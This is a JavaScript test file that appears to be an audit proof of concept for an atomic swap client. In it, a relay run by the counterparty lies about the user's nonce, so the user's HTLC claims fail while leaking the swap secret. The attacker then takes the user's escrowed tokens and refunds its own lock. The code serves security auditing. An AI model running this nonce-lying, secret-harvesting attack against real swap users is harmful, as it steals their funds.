// PoC (finding N1, user side): BUY. The client's keySigner signs every IceRoot transaction with the
// nonce and fee schedule of m.ice, the first configured relay, and then submits the bytes to every
// relay. IceRoot takes a transaction only with nonce = the sender's nonce + 1. A resolver that runs
// the user's first relay answers /account/details with a wrong nonce: each ROOT claim the user signs
// carries the secret to that relay and is refused by every honest node. The resolver reads the
// secret from the submitted bytes, claims the user's tokens, and refunds its ROOT after expiry.
import { test } from "node:test";
import assert from "node:assert/strict";
import { createMarket, advance, takeQuote, keySigner } from "../../src/client/swap.mjs";
import { IceRootApi } from "../../src/iceroot/api.mjs";
import { DEFAULT_TIMING } from "../../src/protocol.mjs";
import { ESCROW_ABI, NATIVE } from "../../src/evm.mjs";
import { HRP, ICE_CHAIN_ID, ICE_GENESIS, ROOT, setup, startFakeIce } from "../../test/helpers/resolver-harness.mjs";
import { fakePool, jsonRpcAccount, swapRecord } from "../../audit/resolver-vs-user/helpers.mjs";
import { enforceNonce, iceCore, lyingRelay } from "./poc-lib.mjs";

async function run({ lie }) {
  const ice = await startFakeIce();
  enforceNonce(ice);
  const env = await setup({ ice }); // the harness's EVM, escrow and node (its resolver stays idle)
  const liar = await lyingRelay(ice.url); // run by the counterparty, listed first by the user
  const honest = await lyingRelay(ice.url);
  const { core, chain } = await iceCore();
  const key = core.keyFromSeed(chain, "c1".repeat(32));
  ice.setBalance(key.address, 50n * ROOT); // for the claim fee
  const expect = { chainId: ICE_CHAIN_ID, genesisHash: ICE_GENESIS };
  const apis = [new IceRootApi(liar.url, { expect }), new IceRootApi(honest.url, { expect })];
  const cfg = { ice: { genesisHash: ICE_GENESIS, hrp: HRP }, evm: { chainId: 31337, escrow: env.evm.escrow.address, fromBlock: 0, minConfirmations: 1 }, timing: DEFAULT_TIMING };
  const m = createMarket(cfg, { pool: fakePool(), evmPub: env.evm.pub, ice: apis[0], iceAll: apis });
  const USER = 3, ATTACKER = 4;
  const attackerIce = env.resolverIce; // any IceRoot address: the counterparty's
  const { rec, quote } = swapRecord({ side: "buy", token: NATIVE, escrow: env.evm.escrow.address, userEvm: env.evm.accounts[USER], resolverEvm: env.evm.accounts[ATTACKER], tokenAmount: 10n ** 16n });
  rec.request.userIce = key.address;
  Object.assign(quote, { userIce: key.address, resolverIce: attackerIce });
  const evm = { pub: env.evm.pub, wallet: env.evm.wallet(USER), account: jsonRpcAccount(env.evm.accounts[USER]) };
  await takeQuote(m, rec, quote, { evm });
  // The counterparty locks ROOT for the user: right terms, final, 1 350 blocks.
  const h = ice.state.height;
  const rootLock = ice.addLock({ sender: attackerIce, recipient: key.address, amount: BigInt(rec.request.rootAmount), hashLock: rec.request.hashLock, expiryHeight: h + DEFAULT_TIMING.iceShortBlocks, createdHeight: h - 20 });
  if (lie) liar.rule = (route, body, json) => (route === "/account/details" && body.account_identifier?.address === key.address ? { ...json, nonce: String(BigInt(json.nonce) + 3n), mempool_nonce: String(BigInt(json.mempool_nonce) + 3n) } : undefined);
  const signer = keySigner({ core, chain, key, ice: apis[0], iceAll: apis });
  for (let i = 0; i < 6; i++) {
    await advance(m, rec, { evm, iceSigner: signer, persist: () => {} }).catch(() => {});
    await env.advance(40); // past the 30 s resend wait and the read caches
  }
  return { env, ice, liar, honest, rec, rootLock, core, chain, ATTACKER };
}

test("control: with an honest first relay the user's ROOT claim lands", async () => {
  const r = await run({ lie: false });
  try {
    assert.equal(r.ice.state.locks.get(r.rootLock).state, "claimed");
  } finally {
    await r.env.close();
    r.liar.close();
    r.honest.close();
  }
});

test("BUY: the first relay's nonce makes every user claim invalid while it collects the secret", async () => {
  const r = await run({ lie: true });
  try {
    const claims = r.ice.state.submitted.filter((x) => x.kind === "htlc-claim");
    assert.ok(claims.length >= 2, `the user signed and sent the claim ${claims.length} times`);
    assert.ok(claims.every((x) => x.outcome === "bad_nonce"), "every one refused for its nonce");
    assert.equal(r.ice.state.locks.get(r.rootLock).state, "open", "the ROOT was never claimed");
    assert.equal(r.rec.secretOut, true);
    // The counterparty's relay received the claim bytes: the secret is in them.
    const leaked = r.liar.submits.map((b) => r.core.decode(r.chain, b)).find((x) => x.kind === "htlc-claim")?.operation.secret;
    assert.equal(leaked, r.rec.secret, "the counterparty's relay holds the secret");
    // It claims the user's tokens with it (anyone may submit; the escrow pays the recipient).
    await r.env.evm.escrow.as(r.ATTACKER).write("claim", [`0x${r.rec.userLock}`, `0x${leaked}`]);
    assert.equal((await r.env.evm.escrow.read("getLock", [`0x${r.rec.userLock}`])).state, 2, "the user's tokens are gone");
    // and refunds its ROOT once the expiry is final: the user ends with nothing.
    r.ice.mine(DEFAULT_TIMING.iceShortBlocks + 10);
    r.ice.refundDirect(r.rootLock);
    assert.equal(r.ice.state.locks.get(r.rootLock).state, "refunded");
  } finally {
    await r.env.close();
    r.liar.close();
    r.honest.close();
  }
});
